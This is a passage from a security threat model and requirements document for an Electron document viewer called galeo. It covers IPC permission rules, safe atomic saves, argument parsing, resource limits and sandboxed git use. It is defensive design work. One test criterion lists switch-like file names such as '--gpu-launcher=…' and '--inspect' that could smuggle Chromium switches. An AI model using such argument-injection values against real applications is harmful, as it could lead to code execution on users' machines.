on a line its own parse of the file (the shared extractor, in the task worker) shows as a task
item and whose text starts with one, only while the file's hash is still the version the page
read, only when the file's text encodes back to exactly its bytes (so nothing but the box
changes), and saves it as a save is (SR-15).
Moving a tab to another window (v0.3, ADR-019) moves its edit grant and unsaved text in main;
the page never sends them. A window starts a drag of its own tab only by spending real input:
the mouse press that started it, while its button is still down, or an input credit. Another
window takes a tab only by claiming that live drag, once (until half a second after it ended), so a page can't
pull a tab out of another window. The palette's moves spend a credit too, and go only to
another galeo window. The list of those windows (their profiles and the file each shows) is
answered only for input too, so a page can't watch what the other windows show. A torn-off tab's new window is main's, of the tab's profile.
Tab search (v0.4, UX F16) answers only with the sender's own tabs: its open ones and the ones it
closed, by name and folder. Reopening one goes by the id main listed it under in that window's
closed list (never another window's, never a closed window) and spends an input credit; the
file is one the window already had open. Ctrl+Shift+T (the last closed tab or window) spends one
too.
A tab's right-click menu (v0.7, `tabs.menu`) is a native menu main builds for the sender's own tab;
main copies the path and reveals the file itself, and hands the page back only which command it
chose (close, reopen, a move, pin). A choice in that menu is the reader's own click on a menu the
page can't operate, so it earns the window one input credit, as a key press does: Reopen and the
moves the page runs next spend it as their shortcuts do. A dismissed menu earns nothing. Pinning
(`tabs.pin`) only reorders the sender's own tabs and keeps them warm (they count toward no warm
limit, and go under memory pressure only once no other warm tab is left, SR-14); it reads and writes
nothing. *Copy as rich text* puts the rendered document's HTML on the clipboard as galeo shows it,
sanitized; web images keep their URLs, which the app it is pasted into may load (galeo never does);
local images are `galeo://` URLs that name no path.
The document's right-click menu (v0.7, `documents.contextMenu`) is main's too. The page says only
whether a JSON tree or rendered Markdown shows. **Edit** is main's own Ctrl+E: main runs it only for
the window's shown tab, with the same rules and question as the key (ADR-013, ADR-015); the page
can't name a tab or a file. On a link the page also sends its `href`: main offers **Copy link** only for a
link in its own read of the document (as for following one, SR-04) and copies what it resolved itself;
only the reader's choice in the menu writes the clipboard. `documents.linkTarget` (v0.13) answers the same
resolution as text for the status bar, for the document's own links only; it opens and reads nothing. The other choices come back as commands the page already has; a choice
earns one input credit, so **Save** spends it as Ctrl+S does and writes only an edit-enabled file.
Saving a diagram (v0.7, #59) is the one write outside edit mode besides task boxes and PDF
export. On the click, `diagrams.save` spends the input credit and main asks where in its own native
save dialog, then answers the page a one-use token (60 s, this window only) for that file; the page
sends the data with it (`diagrams.write`), so a PNG may take longer to draw than a credit lasts. The page can't answer the dialog or prefill
more than a suggested file name main cleans (no folders, no control characters). Main writes only the
path the reader picked, as a document save writes (SR-15): a new file under the user's umask, an existing
one keeping its mode, owner and links, a symlink written through, and the dialog asks before replacing a
file. The data is an SVG's text
or a PNG's bytes, at most 20 MiB, checked against the format; galeo never opens or runs it. A
compromised page could write content of its choosing to a file the reader names in that dialog,
which the reader is choosing to create anyway.
Exporting to PDF (v0.7, #56) writes the same way: `documents.exportPdf` spends an input credit and
asks in main's save dialog, then answers the page a one-use token (60 s, this window only) instead of
the path; `documents.printPdf` prints the window, whose print stylesheet shows only the page's print
copy of the document (already-sanitized HTML, loading nothing new), into that file, written as a
document save is (SR-15). The
page can choose what it prints, which is what it already shows.
A profile's launcher (v0.7, #60, Linux) is a desktop entry in the user's own applications folder,
written for the sender window's profile only and only for real input: it runs galeo's own command
(the AppImage, or the package entry's command) with `--profile <id>` and files after `--` (SR-13);
names with control characters are refused. Removing it, and deleting the profile, removes only an
entry carrying that profile's mark. On Windows (v0.9, #40) it is a Start menu shortcut, under the same
rules: written for the sender's profile only and on real input, running galeo's own program (the installed
or portable `.exe`) with only `--profile <id>`; galeo removes or renames only a shortcut that runs that
program with that argument, and the uninstaller only `galeo*.lnk` that run its `galeo.exe` with
`--profile`, its paths passed to PowerShell as environment variables. On macOS the Dock menu lists the
profiles' names, which only open a window in that profile.
Find in all tabs (v0.4, ADR-024) searches only the sender's own open tabs: their files, which the
window already shows, or the unsaved text main keeps for them. It answers with counts and short
snippets by tab id. It reads nothing the page couldn't already read, so it spends no credit.
*AC*: tests showing a renderer-originated `write` to a non-edit-enabled path is rejected, and
that reads of paths never surfaced to the user are rejected; that Ctrl+E on a missing file is
refused by main, and that a tab the page makes active just before Ctrl+E is asked about, not
enabled (`edit.spec`); that a window can't take a tab no drag offered, or start a drag or a
palette move or list the other windows without input, or reopen a closed tab or window without
input, or a closed tab by id from another window
(`tab-handlers.test`).

(v0.8, ADR-034) A window may watch one folder, granted only by `--watch <dir>` or main's folder dialog
spending an input credit. Main lists it (names, sizes, times; never content) to 4 levels inside its real
path, never entering symlinked folders, and gives the page entry ids; opening an entry goes by id through
the normal open path, after main checks again that the entry's real path is still inside the folder (one
written into it could be swapped for a link out of it after the listing). *Open all new* asks main's own
question before opening more than 20 tabs on one click. The page never sends a path. A watched folder saved
in the session is validated on load. Since v0.12 (ADR-042) main also reads the Markdown entries of the list
(at most 1 MB each, 4 at a time) and counts their task items in its task worker, with the page's own parse,
and compares an opened entry's text with its last-seen record (SR-18). Only the counts and a changed flag
reach the page; nothing read is kept.

**SR-13 — Arguments are data.** The launcher passes file arguments after a `--` separator and as
absolute paths. The `.desktop` entry uses `%F`. Main parses argv with a strict schema and never
forwards it to Chromium switches; the one Chromium switch a user may pass is `--no-sandbox`,
before the `--` separator, at first launch (SR-01). `second-instance` data is treated like argv:
files to open and the few documented flags, nothing else (a forwarded `--no-sandbox` is ignored).
(v0.8) `--watch <dir>` takes the next argument as the folder to watch, before `--` (ADR-034).
Chromium itself acts on switches anywhere before `--`, so on Linux every entry point (desktop
entry, `/usr/bin/galeo`, AppImage, `gal`) goes through the launcher's argument handling
(ADR-009). macOS's `galeo` command is a copy of `gal` too; Finder hands files over as `open-file`
events, never argv. Windows has no wrapper: Explorer's "Open with" runs `galeo.exe -- "%1"`, and
`galeo.cmd` runs `galeo.exe --galeo-command -- %*`, so every argument it is given comes after `--`,
where Chromium reads no switch, and main reads them as `gal` does: galeo's flags, any other option
refused, files. cmd and PowerShell don't expand wildcards for a program, but Git Bash, MSYS2 and
Cygwin do (A7), which is why `galeo.cmd` keeps nothing before `--`. At first launch, main refuses to start when a switch follows a file name without `--`.
*AC*: tests with switch-like file names (`--inspect`, `--gpu-launcher=…`, `--no-sandbox`) after
`--` open them as files.
The one program main runs itself (v0.3) is fontconfig's `fc-list`, for the font pickers: found on
`PATH` by name, started without a shell, with fixed arguments and nothing from the page; its output
is data (family names a setting couldn't hold are dropped, the rest are quoted and escaped into the
font tokens). *AC*: adapter tests with a fake runner; the no-network suite opens the pickers under
`strace -f`, which follows the child.

**SR-14 — Bounded work.**
- Size thresholds from the PRD apply: Markdown over 5 MB is shown as source; binary files are
  detected.
- Parsing and rendering run off the UI thread where possible. Time budgets (initially 2 s) are
  enforced by **terminating and respawning the worker**, both the renderer's render worker and
  main's link/image extraction worker; the tab falls back to source view. The reader can ask to
  render it anyway, under a longer budget (60 s) that is enforced the same way. CSV/TSV tables have
  their own budget (30 s), and past the 100 MB table limit the reader can ask for a table up to the
  256 MB read cap, under the 60 s budget (ADR-020). Any render can be cancelled after 5 s, which
  replaces the worker the same way.
- Mermaid (`maxTextSize`, `maxEdges`) and KaTeX (`maxExpand`, `maxSize`) have limits; one failing
  block shows an inline error.
- The diff reader (ADR-039) is linear in the input, with no backtracking regular expressions; a
  patch over 20 MB or 500,000 lines opens as source.
- The JSON and CSV readers (ADR-018) are linear, with no backtracking regular expressions: a JSON
  tree stops at 10 MB, 200,000 nodes or 1,000 levels of nesting; a table shows its first
  1,000,000 rows and stops at 10,000,000 fields (its offsets' memory) or a row of more than
  10,000 columns; past these the file is source. The views draw only the rows in view, and the
  table only the columns in view, each cell at most 1,000 characters.
- The own file watcher watches only open files (via their parent directories), coalesces events,
  and caps its rate.
- A watched folder (ADR-034): the first scan stops at 50,000 files or 3 s, at most 1,000 folders are
  watched (then polled), and the list keeps the newest 200 entries. The polled folders have no cap: an
  agent that keeps creating folders inside the watched one keeps main listing them every 3 s. Accepted
  (owner, v0.8 audit): it is the folder the reader chose to watch, and stopping the watch ends it.
- Re-reads of a changed file (ADR-033) run one at a time per tab. Main keeps a copy of the bytes it
  last sent only for files of 1 MiB or more, at most 512 MiB for all tabs, dropping the least recently
  read first; an append is sent only after an exact byte compare of the file's start.
- `fc-list` (the font pickers' list) gets 5 s and 4 MB of output; past either it is stopped and the
  pickers offer the bundled fonts only. A list is kept for the app's life, so it runs once; a
  failure is logged and stands for a minute before `fc-list` runs again.
- Find in all tabs (ADR-024) decodes and searches each tab's file in main's task worker under a
  5 s budget, enforced the same way; a tab past it is listed as not searched. Counts stop at 10,000
  per tab, with 20 snippets of at most 40 characters either side of a match. A newer query from the
  window stops the older search before its next tab.
- The quick-open walker is bounded (file count, depth, time), does not follow symlinks out of the
  root, and detects loops.
- Before inserting a document, the renderer sends main a "rendering tab X" breadcrumb. If a
  renderer crashes, galeo reloads the window with its tabs hibernated and marks the
  breadcrumb tab "crashed" so it is not auto-rendered again. After 3 crashes within a minute it
  stops reloading the tabs and shows a crash-loop message (Try again · Close window).
*AC*: a fuzz/pathological corpus in CI finishes within budgets without hangs; a crash-recovery
e2e test.

**SR-15 — Safe saves (v0.2, ADR-013).**
- Writes are atomic (temp file in the same directory, `fsync`, rename), except where a rename
  would change what the file is: a hard-linked file, or one whose owner or group the temp file
  can't take, is written in place; that write doesn't follow a symlink, and refuses a file other
  than the one main checked (swapped in by someone else between the check and the write).
- A symlinked file is written through to its target; mode and ownership are preserved. A file
  the user can't write is not replaced.
- A save that would write more bytes than a read takes (256 MB, counted after encoding, since
  the channel's cap counts characters) is refused and writes nothing.
- A crash between creating the temp file and the rename leaves the temp file behind. The next
  write of the same file removes such leftovers older than an hour: only its own name pattern
  (`.<name>.<uuid>.tmp`), only regular files the user owns, never a symlink, and logs each one.
- Before writing, main compares the hash of the file's current bytes with the version the user
  loaded. On mismatch it refuses the save (UX F12) and never overwrites silently: the page asks
  the user first (*Keep mine* / *Load theirs*).
- A file deleted while it had unsaved edits is written back only on the user's *Save again*, and
  only if it is still gone; one that came back in the meantime is a mismatch. As with any save,
  a write by another program between main's check and its write isn't detected.
*AC*: e2e tests for concurrent external writes, a deleted file, symlinks and permissions (`edit.spec`); the
write path's atomic, in-place and refusal cases, and the leftover sweep, in the file system
adapter's tests; the size cap in the save's unit tests. A crash in
the middle of a save has no automated test: the atomic path writes the whole temp file before
the rename that replaces the old one.

**SR-16 — Local metadata hygiene.** Config and state directories are created `0700` and files
`0600`. On Windows those modes do nothing: config and state live in `%APPDATA%\galeo` and the cache in
`%LOCALAPPDATA%\galeo`, inside the user's profile, whose inherited ACLs admit only the user, SYSTEM and
administrators; Chromium's data (`State\chromium`) is there too, in the roaming part. Session files, their rotated snapshots, and recent files store paths, view state,
scroll positions and the names the reader gives tab groups (ADR-043) only, never document content. Recent files are capped at 200 per profile, and
there is a "Clear recent files" command per profile. Crash dumps stay local, and the crash
reporter is not enabled for upload. A tab's unsaved text stays in main's memory, also when the tab
moves to another window or profile (ADR-019), up to the save cap (256 MB in UTF-8): past it, main
keeps the last text that fit and the tab stays marked unsaved.
Since v0.12 two exceptions: the text last seen of each file in a tab, and notes with the text they quote
(SR-18).
*AC*: tests for file modes and for no document content in state files other than `seen/` and `notes/`.

**SR-17 — Robust configuration.** Settings and session files are schema-validated on load, and
galeo never crashes on them:
- **User-editable config** (`settings.json`, `profile.json`, `custom.css`): an invalid file is
  **left untouched**; galeo keeps using the last valid settings (defaults if there never were
  any) and shows a notice naming the file. It is never overwritten while invalid (ADR-005).
- **App-written state** (sessions): an invalid file is backed up, then the newest valid snapshot
  (`session.json.1…3`) is restored, and only then defaults.
 Custom CSS is applied only inside the document container and the app theme
layer; it cannot hide the tab bar or status bar (app chrome styles have precedence).
*AC*: tests with corrupt, huge and hostile settings and session files, including a hand edit
that stays untouched and a session recovered from a snapshot.

**SR-18 — Last-seen copies and notes (ADR-040, ADR-041).** Change marks keep, per profile, the
text the reader last saw of each file: one gzip file per document in `profiles/<id>/seen/`, the folder `0700` and each file `0600`,
named by the SHA-256 of the path. Main takes the path from its own tab registry, never from the page; the
page sends at most 2 M characters a document. A record lives while its file is in one of the profile's
tabs or its closed-tab list, and goes in a sweep at start and after each session save; deleting the
profile deletes the folder. All records of a profile together stay under 64 MB; the ones seen longest ago
go first. An unreadable or oversized record is deleted, never parsed further.
Notes (ADR-041) follow the same rules in `profiles/<id>/notes/`: one JSON file per document, `0600` in a
`0700` folder, named by the SHA-256 of the path that main takes from its registry, swept with the same
tab history and deleted with the profile or by *Clear notes*. The page sends at most 200 notes a document,
each quote at most 2,000 characters and each note at most 10,000, and a record over 1 MB is refused; an
unreadable or oversized record is deleted, never parsed further. The clipboard is written only on the
reader's own click or key.
*AC*: unit tests for the modes, the cap, the sweep and refusals; e2e for marks and notes after a restart.

**SR-19 — Running `git` read-only (ADR-040).** Main runs `git` only for *Compare with last commit*: found
on the absolute entries of `PATH` only, run without a shell, in the file's folder, as
`git -c core.fsmonitor=false -c protocol.allow=never --no-pager show HEAD:./<file name>`, with
`GIT_NO_LAZY_FETCH=1`, `GIT_TERMINAL_PROMPT=0`, `GIT_OPTIONAL_LOCKS=0`, `GIT_CONFIG_NOSYSTEM=1` and `LC_ALL=C`, a
5-second timeout and an 8 MB output cap. At most one runs per tab (a repeat call meanwhile gets its result)
and four per window (the others wait), so a compromised page can't pile up processes. No other git command is run; showing a blob runs no hooks and
no textconv. No git, not a repository, a file not in `HEAD`, a timeout or the cap each end as a reason
shown in the status bar, never an error.
*AC*: unit tests for the arguments, the environment and the limits; e2e against a test repository, with no repository
and with no `git` on `PATH`.

## 6. Did we do a good job? Coverage check

- Every trust boundary B1–B8 has at least one threat analysed: B1 (T7, T18), B2 (T11), B3 (T6, T15, T19),
  B4 (T8–T10, T14, T18, T24, T25), B5 (T1, T4, T8, T12, T13, T17), B6 (T3), B7 (T2), B8 (T5, T17, T20, T21).
- Every entry point in §2 maps to requirements: content (SR-01–03, SR-14); links (SR-04, SR-05);
  desktop hand-over (SR-13); same-user processes (T11 accepted, SR-16, SR-17); supply chain
  (SR-08–10).
- Every threat has a decision. The accepted risks (T11, T16, T21, and the T6 residual for forged drop
  grants) are documented with an owner.

## 7. Keeping it alive

Revisit this model when any of these arrive:
- a new entry point (an OS URL scheme, a plugin system, a "watch folder", an agent integration);
- new rendered formats that execute or embed content (HTML files, SVG as documents, PlantUML via
  a local Java process, Graphviz via WASM);
- any network feature (update checks, sync);
- Flatpak packaging (changes B4 and B7), or macOS/Windows becoming official: their entry points
  (macOS `open-file` events, Windows registry file associations) already ship in the previews and
  are covered by SR-13, but signing changes B8;
- an npm distribution channel (generic Electron binary: SR-08 does not hold for it);
- a change of shell (ADR-001 revisit triggers).

Before each release, a security audit verifies every SR requirement against the code, and the release
checklist records the result. Published audits: [v0.1](audits/2026-10-07-v0.1.md), [v0.2](audits/2026-10-10-v0.2.md),
[v0.3](audits/2026-10-20-v0.3.md), [v0.4](audits/2026-10-28-v0.4.md), [v0.5](audits/2026-11-02-v0.5.md) and
[v0.5.1](audits/2026-11-04-v0.5.1.md).
